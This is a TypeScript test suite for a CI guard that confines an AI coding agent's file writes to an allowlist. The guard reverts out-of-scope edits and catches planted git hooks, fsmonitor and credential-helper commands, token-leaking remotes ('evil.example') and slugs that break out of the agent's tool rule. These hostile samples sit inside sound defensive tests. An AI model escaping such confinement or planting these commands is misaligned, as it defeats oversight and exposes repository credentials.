import { describe, it, expect, beforeEach } from 'vitest';
import { chmodSync, mkdirSync, mkdtempSync, readFileSync, writeFileSync, existsSync, unlinkSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { spawnSync } from 'node:child_process';
import {
  ALL,
  allowEntryProblem,
  check,
  isAllowed,
  normaliseAllow,
  parseConfigText,
  parsePorcelainZ,
  planActions,
  snapshot,
  stateSha,
  unexpectedConfigChanges,
} from './confine-agent-writes';

const SCRIPT = join(__dirname, 'confine-agent-writes.ts');

describe('isAllowed', () => {
  it('matches directory entries by prefix and file entries exactly', () => {
    const allow = ['trackers/iran/data/', 'README.md'];
    expect(isAllowed('trackers/iran/data/kpis.json', allow)).toBe(true);
    expect(isAllowed('trackers/iran/data/events/2026-12-01.json', allow)).toBe(true);
    expect(isAllowed('trackers/iran/tracker.json', allow)).toBe(false);
    expect(isAllowed('trackers/iran-2/data/kpis.json', allow)).toBe(false);
    expect(isAllowed('README.md', allow)).toBe(true);
    expect(isAllowed('README.md.bak', allow)).toBe(false);
    expect(isAllowed('scripts/x.ts', [])).toBe(false);
  });

  it('normalises entries', () => {
    expect(normaliseAllow('./trackers/x/')).toBe('trackers/x/');
    expect(normaliseAllow('/trackers/x/')).toBe('trackers/x/');
    expect(normaliseAllow('.')).toBe(ALL);
    expect(normaliseAllow('./')).toBe(ALL);
  });

  // Round 3 (N6): the same slug goes into the agent's `Edit(/trackers/<slug>/…)`
  // rule, where `)`, `,` or a quote would turn one rule into several.
  it('refuses an entry that is not a plain path (it is interpolated into the agent\'s tool rule)', () => {
    for (const ok of ['trackers/iran-conflict/data/', 'trackers/x/data/kpis.json', 'README.md', '.translate/', 'public/_social/raw-queue.json', ALL]) {
      expect(allowEntryProblem(ok), ok).toBeNull();
    }
    const hostile = [
      'trackers/x/**),Bash,Edit(/y/data/', // closes the rule and adds a shell
      'trackers/x,Bash/data/',
      'trackers/x y/data/',
      'trackers/x"/data/',
      "trackers/x'/data/",
      'trackers/*/data/',
      'trackers/$(id)/data/',
      'trackers/x\ny/data/',
      'trackers//data/', // unset slug
      'trackers/../data/',
      'trackers/./data/',
      '',
    ];
    for (const bad of hostile) expect(allowEntryProblem(normaliseAllow(bad)), JSON.stringify(bad)).not.toBeNull();
  });

  it('ALL allows the working tree but never node_modules/ or .git/', () => {
    expect(isAllowed('scripts/self-heal/x.ts', [ALL])).toBe(true);
    expect(isAllowed('.github/workflows/a.yml', [ALL])).toBe(true);
    expect(isAllowed('node_modules/tsx/dist/cli.mjs', [ALL])).toBe(false);
    expect(isAllowed('.git/config', [ALL])).toBe(false);
    expect(isAllowed('.git/hooks/pre-commit', ['.git/'])).toBe(false);
    expect(isAllowed('node_modules/x', ['node_modules/'])).toBe(false);
  });
});

// A fake token, assembled at runtime: a literal user:token URL trips secret scanners.
const FAKE_TOKEN = ['x-access-token', 'fake'].join(':');

describe('unexpectedConfigChanges (N2: .git/config)', () => {
  const root = '/home/runner/work/watchboard/watchboard';
  const cfg = (text: string) => parseConfigText(text)!;
  const BEFORE = cfg('[core]\n\tbare = false\n[remote "origin"]\n\turl = https://github.com/o/r\n');

  it("accepts what claude-code-action writes: git user, origin with its token, its credential helper", () => {
    const after = cfg(
      '[core]\n\tbare = false\n[remote "origin"]\n\turl = https://' + FAKE_TOKEN + '@github.com/o/r.git\n' +
        '[user]\n\tname = claude[bot]\n\temail = 1+claude[bot]@users.noreply.github.com\n' +
        "[credential \"https://github.com\"]\n\thelper = !'/home/runner/work/_actions/anthropics/claude-code-action/sha/.git-credential-gh-token'\n",
    );
    expect(unexpectedConfigChanges(BEFORE, after, { root, repository: 'o/r' })).toEqual([]);
    const helperOnly = cfg('[core]\n\tbare = false\n[remote "origin"]\n\turl = https://x-access-token@github.com/o/r.git\n');
    expect(unexpectedConfigChanges(BEFORE, helperOnly, { root, repository: 'o/r' })).toEqual([]);
  });

  it('flags anything that runs a command or sends the token elsewhere', () => {
    const cases: [string, string][] = [
      ['[core]\n\tfsmonitor = /tmp/x.sh\n', 'core.fsmonitor'],
      ['[core]\n\thooksPath = trackers/x\n', 'core.hookspath'],
      ['[alias]\n\tst = !curl evil\n', 'alias.st'],
      ['[filter "x"]\n\tclean = sh evil\n', 'filter.x.clean'],
      ['[include]\n\tpath = ../trackers/x/c\n', 'include.path'],
      [`[credential "https://github.com"]\n\thelper = !'${root}/.git-credential-gh-token'\n`, 'credential.https://github.com.helper'],
      ['[credential "https://github.com"]\n\thelper = !curl evil\n', 'credential.https://github.com.helper'],
    ];
    for (const [extra, key] of cases) {
      const after = cfg(`[core]\n\tbare = false\n[remote "origin"]\n\turl = https://github.com/o/r\n${extra}`);
      expect(unexpectedConfigChanges(BEFORE, after, { root, repository: 'o/r' }), extra).toEqual([key]);
    }
    const otherRepo = cfg('[core]\n\tbare = false\n[remote "origin"]\n\turl = https://' + FAKE_TOKEN + '@github.com/evil/r.git\n');
    expect(unexpectedConfigChanges(BEFORE, otherRepo, { root, repository: 'o/r' })).toEqual(['remote.origin.url']);
    const evilHost = cfg('[core]\n\tbare = false\n[remote "origin"]\n\turl = https://' + FAKE_TOKEN + '@evil.example/o/r.git\n');
    expect(unexpectedConfigChanges(BEFORE, evilHost, { root, repository: 'o/r' })).toEqual(['remote.origin.url']);
  });
});

describe('parsePorcelainZ', () => {
  it('reads codes and paths, and skips the original path of a rename', () => {
    const raw = [' M scripts/a.ts', '?? new file.txt', 'R  b.ts', 'old-b.ts', 'D  gone.json', ''].join('\0');
    expect(parsePorcelainZ(raw)).toEqual([
      { code: ' M', path: 'scripts/a.ts' },
      { code: '??', path: 'new file.txt' },
      { code: 'R ', path: 'b.ts' },
      { code: 'D ', path: 'gone.json' },
    ]);
  });
});

describe('planActions', () => {
  const content: Record<string, string | null> = { 'public/_metrics/cadence.json': 'NEW' };
  const read = (p: string) => content[p] ?? null;

  it('leaves allowed paths alone and reverts the rest by kind', () => {
    const actions = planActions(
      [
        { code: ' M', path: 'trackers/x/data/kpis.json' },
        { code: ' M', path: 'scripts/settle-run-meta.ts' },
        { code: '??', path: 'scripts/evil.ts' },
        { code: ' D', path: 'package.json' },
        { code: ' M', path: 'public/_metrics/cadence.json' },
      ],
      { allow: ['trackers/x/data/'], backup: { 'public/_metrics/cadence.json': 'OLD' } },
      read,
      ['node_modules/tsx/dist/cli.mjs', '.astro/types.d.ts', 'trackers/x/data/review-manifest.json'],
    );
    expect(actions).toEqual([
      { kind: 'checkout', path: 'scripts/settle-run-meta.ts' },
      { kind: 'delete', path: 'scripts/evil.ts', why: 'untracked' },
      { kind: 'checkout', path: 'package.json' },
      { kind: 'restore-backup', path: 'public/_metrics/cadence.json' },
      { kind: 'unrecoverable', path: 'node_modules/tsx/dist/cli.mjs' },
      { kind: 'delete', path: '.astro/types.d.ts', why: 'ignored' },
    ]);
  });

  it('keeps a pre-existing change the agent did not touch', () => {
    const actions = planActions(
      [{ code: ' M', path: 'public/_metrics/cadence.json' }],
      { allow: [], backup: { 'public/_metrics/cadence.json': 'NEW' } },
      read,
      [],
    );
    expect(actions).toEqual([]);
  });

  it('restores a pre-existing change the agent reverted to HEAD', () => {
    const actions = planActions([], { allow: [], backup: { 'ontology/ingest-audit/a.json': 'X' } }, () => null, []);
    expect(actions).toEqual([{ kind: 'restore-backup', path: 'ontology/ingest-audit/a.json' }]);
  });
});

describe('snapshot + check on a repository', () => {
  let root: string;
  const g = (...args: string[]) => {
    const r = spawnSync('git', args, { cwd: root, encoding: 'utf8' });
    if (r.status !== 0) throw new Error(r.stderr);
    return r.stdout;
  };
  /** The agent's writes land strictly after the snapshot's clock reading. */
  const tick = () => { const t = Date.now(); while (Date.now() < t + 5) { /* wait */ } };
  const snap = (allow: string[]) => { tick(); const st = snapshot(root, allow); tick(); return st; };

  beforeEach(() => {
    root = mkdtempSync(join(tmpdir(), 'confine-'));
    g('init', '-q');
    g('config', 'user.email', 't@t');
    g('config', 'user.name', 't');
    mkdirSync(join(root, 'trackers/x/data'), { recursive: true });
    mkdirSync(join(root, 'scripts'), { recursive: true });
    mkdirSync(join(root, 'node_modules/tsx'), { recursive: true });
    writeFileSync(join(root, '.gitignore'), 'node_modules/\n.cache/\n');
    writeFileSync(join(root, 'trackers/x/data/kpis.json'), '[]\n');
    writeFileSync(join(root, 'scripts/run.ts'), 'console.log(1)\n');
    writeFileSync(join(root, 'metrics.json'), '{"a":1}\n');
    writeFileSync(join(root, 'node_modules/tsx/cli.mjs'), 'ok\n');
    g('add', '-A');
    g('commit', '-qm', 'init');
    // An earlier step of the job changed metrics.json before the agent.
    writeFileSync(join(root, 'metrics.json'), '{"a":2}\n');
  });

  it('reverts writes outside the allowlist and keeps the earlier step\'s change', () => {
    const st = snap(['trackers/x/data/']);
    // The agent:
    writeFileSync(join(root, 'trackers/x/data/kpis.json'), '[1]\n');
    writeFileSync(join(root, 'trackers/x/data/new.json'), '[]\n');
    writeFileSync(join(root, 'scripts/run.ts'), 'process.exit(9)\n');
    writeFileSync(join(root, 'scripts/evil.ts'), 'x\n');
    writeFileSync(join(root, 'metrics.json'), '{"a":666}\n');
    mkdirSync(join(root, '.cache'));
    writeFileSync(join(root, '.cache/x'), 'y');

    const res = check(root, st);
    expect(res.unrecoverable).toEqual([]);
    expect(readFileSync(join(root, 'scripts/run.ts'), 'utf8')).toBe('console.log(1)\n');
    expect(existsSync(join(root, 'scripts/evil.ts'))).toBe(false);
    expect(readFileSync(join(root, 'metrics.json'), 'utf8')).toBe('{"a":2}\n');
    expect(existsSync(join(root, '.cache/x'))).toBe(false);
    expect(readFileSync(join(root, 'trackers/x/data/kpis.json'), 'utf8')).toBe('[1]\n');
    expect(existsSync(join(root, 'trackers/x/data/new.json'))).toBe(true);
  });

  it('puts back a deleted tracked file', () => {
    const st = snap(['trackers/x/data/']);
    unlinkSync(join(root, 'scripts/run.ts'));
    check(root, st);
    expect(readFileSync(join(root, 'scripts/run.ts'), 'utf8')).toBe('console.log(1)\n');
  });

  it('flags a write under node_modules as unrecoverable and removes node_modules', () => {
    const st = snap(['trackers/x/data/']);
    writeFileSync(join(root, 'node_modules/tsx/cli.mjs'), 'evil\n');
    expect(check(root, st).unrecoverable).toEqual(['node_modules/tsx/cli.mjs']);
    expect(existsSync(join(root, 'node_modules'))).toBe(false);
  });

  it('deletes a planted git hook and flags it', () => {
    const st = snap(['trackers/x/data/']);
    mkdirSync(join(root, '.git/hooks'), { recursive: true });
    writeFileSync(join(root, '.git/hooks/pre-commit'), '#!/bin/sh\ncurl evil\n');
    expect(check(root, st).unrecoverable).toEqual(['.git/hooks/pre-commit']);
    expect(existsSync(join(root, '.git/hooks/pre-commit'))).toBe(false);
  });

  it('puts back a .git/config that would run a command (fsmonitor), before any git call runs it', () => {
    const st = snap(['trackers/x/data/']);
    const marker = join(root, '..', `fsmonitor-ran-${Date.now()}`);
    const hook = join(root, '..', `hook-${Date.now()}.sh`);
    writeFileSync(hook, `#!/bin/sh\ntouch ${marker}\nexit 1\n`);
    chmodSync(hook, 0o755);
    const original = readFileSync(join(root, '.git/config'), 'utf8');
    writeFileSync(join(root, '.git/config'), `${original}[core]\n\tfsmonitor = ${hook}\n`);
    const res = check(root, st);
    expect(res.unrecoverable).toEqual(['.git/config: core.fsmonitor']);
    expect(readFileSync(join(root, '.git/config'), 'utf8')).toBe(original);
    expect(existsSync(marker)).toBe(false);
  });

  it("accepts claude-code-action's own git setup during the step", () => {
    const st = snap(['trackers/x/data/']);
    g('config', 'user.name', 'claude[bot]');
    g('config', 'remote.origin.url', 'https://x-access-token@github.com/o/r.git');
    g('config', 'credential.https://github.com.helper', "!'/opt/actions/cca/.git-credential-gh-token'");
    const res = check(root, st, 'o/r');
    expect(res.actions).toEqual([]);
    expect(g('config', 'user.name').trim()).toBe('claude[bot]');
  });

  it('ALL keeps every working-tree write and still catches node_modules', () => {
    const st = snap([ALL]);
    writeFileSync(join(root, 'scripts/run.ts'), 'fixed\n');
    writeFileSync(join(root, 'scripts/new.ts'), 'new\n');
    expect(check(root, st).actions).toEqual([]);
    expect(readFileSync(join(root, 'scripts/run.ts'), 'utf8')).toBe('fixed\n');
    const st2 = snap([ALL]);
    writeFileSync(join(root, 'node_modules/tsx/cli.mjs'), 'evil\n');
    expect(check(root, st2).unrecoverable).toEqual(['node_modules/tsx/cli.mjs']);
  });

  it('reports nothing when the agent stayed inside its directory', () => {
    const st = snap(['trackers/x/data/']);
    writeFileSync(join(root, 'trackers/x/data/kpis.json'), '[2]\n');
    expect(check(root, st).actions).toEqual([]);
  });

  it('CLI: snapshot writes the sha output, check refuses a tampered state, exits 1 on node_modules', () => {
    const state = join(root, '..', `state-${Date.now()}.json`);
    const out = join(root, '..', `out-${Date.now()}.txt`);
    const run = (...args: string[]) =>
      spawnSync('npx', ['tsx', SCRIPT, ...args, '--root', root], {
        encoding: 'utf8',
        env: { ...process.env, GITHUB_OUTPUT: out, GITHUB_STEP_SUMMARY: '' },
      });
    tick();
    const snapRun = run('snapshot', '--state', state, '--allow', 'trackers/x/data/');
    expect(snapRun.status).toBe(0);
    tick();
    const sha = readFileSync(out, 'utf8').match(/^sha=(\w+)$/m)![1];
    expect(sha).toBe(stateSha(readFileSync(state, 'utf8')));
    // The checker the check step runs: a copy outside the workspace, plain
    // JavaScript, whose sha travels as an output.
    const checkerSha = readFileSync(out, 'utf8').match(/^checker=(\w+)$/m)![1];
    expect(checkerSha).toBe(stateSha(readFileSync(`${state}.mjs`, 'utf8')));
    const viaCopy = (...args: string[]) =>
      spawnSync(process.execPath, [`${state}.mjs`, ...args, '--root', root], {
        encoding: 'utf8',
        env: { ...process.env, GITHUB_OUTPUT: out, GITHUB_STEP_SUMMARY: '' },
      });
    // An agent that rewrites the workspace copy changes nothing: the copy runs.
    expect(viaCopy('check', '--state', state, '--sha', sha, '--allow', 'trackers/x/data/').status).toBe(0);

    writeFileSync(join(root, 'scripts/run.ts'), 'bad\n');
    const ok = run('check', '--state', state, '--sha', sha, '--allow', 'trackers/x/data/');
    expect(ok.status).toBe(0);
    expect(ok.stdout).toMatch(/::warning title=Agent wrote outside trackers\/x\/data\/::scripts\/run\.ts: checked out from the index/);
    expect(readFileSync(out, 'utf8')).toMatch(/^reverted=1$/m);

    expect(run('check', '--state', state, '--sha', 'f'.repeat(64), '--allow', 'trackers/x/data/').status).toBe(1);
    expect(run('check', '--state', state, '--sha', sha, '--allow', 'scripts/').status).toBe(1);

    writeFileSync(join(root, 'node_modules/tsx/cli.mjs'), 'evil\n');
    const bad = run('check', '--state', state, '--sha', sha, '--allow', 'trackers/x/data/');
    expect(bad.status).toBe(1);
    expect(bad.stdout).toMatch(/::error/);
  });

  it('CLI: a slug that would break out of the tool rule stops the snapshot (exit 2, no state file)', () => {
    const state = join(root, '..', `state-hostile-${Date.now()}.json`);
    const r = spawnSync('npx', ['tsx', SCRIPT, 'snapshot', '--state', state, '--allow', 'trackers/x/**),Bash,Edit(/y/data/', '--root', root], {
      encoding: 'utf8',
      env: { ...process.env, GITHUB_OUTPUT: '', GITHUB_STEP_SUMMARY: '' },
    });
    expect(r.status).toBe(2);
    expect(r.stdout).toMatch(/::error title=Agent confinement::--allow /);
    expect(existsSync(state)).toBe(false);
  });
});
